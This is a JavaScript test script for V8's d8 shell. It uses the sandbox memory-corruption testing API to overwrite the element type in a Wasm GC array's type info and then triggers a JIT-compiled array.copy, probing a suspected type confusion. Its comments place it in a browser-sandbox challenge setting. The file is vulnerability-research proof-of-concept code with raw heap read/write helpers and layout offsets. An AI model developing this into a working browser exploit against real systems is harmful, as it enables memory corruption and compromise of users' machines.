// Private, test-only diagnostic for the suspected JIT Wasm GC array.copy
// TypeInfo/layout mismatch. Run ONLY with an isolated x64 d8 built with
// v8_enable_memory_corruption_api=true, --sandbox-testing, and
// --allow-natives-syntax. This is not a standalone JS exploit and must never be
// sent to the public challenge Chrome.

d8.file.execute('test/mjsunit/wasm/wasm-module-builder.js');
if (typeof Sandbox !== 'object' ||
    typeof Sandbox.corruptObjectField !== 'function') {
  throw new Error('requires sandbox-testing memory-corruption API d8');
}

const kHeapObjectTag = 1;
const kMapOffset = 0;
const kMapTypeInfoOffset = 0x14;
const kCanonicalElementTypeOffset = 0x8;
const memory = new DataView(new Sandbox.MemoryView(0, 0x100000000));
function ptr(obj) { return Sandbox.getAddressOf(obj) + kHeapObjectTag; }
function get32(address) {
  return memory.getUint32(address - kHeapObjectTag, true);
}
function set32(address, value) {
  memory.setUint32(address - kHeapObjectTag, value, true);
}

const builder = new WasmModuleBuilder();
const $u8arr = builder.addArray(kWasmI8, {mutability: true});
const $refarr = builder.addArray(kWasmExternRef, {mutability: true});
builder.addFunction('alloc_u8', makeSig([kWasmI32], [wasmRefType($u8arr)]))
    .addBody([kExprLocalGet, 0, kGCPrefix, kExprArrayNewDefault, $u8arr])
    .exportFunc();
builder.addFunction('alloc_ref', makeSig([kWasmI32], [wasmRefType($refarr)]))
    .addBody([kExprLocalGet, 0, kGCPrefix, kExprArrayNewDefault, $refarr])
    .exportFunc();
builder.addFunction(
    'copy_u8',
    makeSig([wasmRefType($u8arr), kWasmI32, wasmRefType($u8arr), kWasmI32,
             kWasmI32], []))
    .addBody([kExprLocalGet, 0, kExprLocalGet, 1, kExprLocalGet, 2,
              kExprLocalGet, 3, kExprLocalGet, 4, kGCPrefix, kExprArrayCopy,
              $u8arr, $u8arr])
    .exportFunc();

const instance = builder.instantiate();
const {alloc_u8, alloc_ref, copy_u8} = instance.exports;
const dst = alloc_u8(64);
const src = alloc_u8(64);
const ref = alloc_ref(1);

print('CONTROL: request top-tier compilation for copy_u8 (Wasm function index 2)');
%WasmTierUpFunction(copy_u8);
print('CONTROL: uncorrupted i8 array.copy, length 64');
copy_u8(dst, 0, src, 0, 64);
print('CONTROL_OK');

// Read the canonical externref type encoding from a genuine ref array, then
// change only the shared i8 WasmTypeInfo field. The i8 Map stride remains intact.
const ref_map = get32(ptr(ref) + kMapOffset);
const ref_type_info = get32(ref_map + kMapTypeInfoOffset);
const ref_raw_element_type =
    get32(ref_type_info + kCanonicalElementTypeOffset);
const src_map = get32(ptr(src) + kMapOffset);
const src_type_info = get32(src_map + kMapTypeInfoOffset);
const old_element_type =
    get32(src_type_info + kCanonicalElementTypeOffset);
print('ABOUT_TO_CORRUPT: TypeInfo element type', old_element_type,
      '-> externref encoding', ref_raw_element_type,
      '; trigger length 64 (> i8 inline threshold)');
set32(src_type_info + kCanonicalElementTypeOffset, ref_raw_element_type);

print('TRIGGER: top-tier copy_u8');
copy_u8(dst, 0, src, 0, 64);
print('RETURNED_NORMALLY: no crash-filtered fault observed');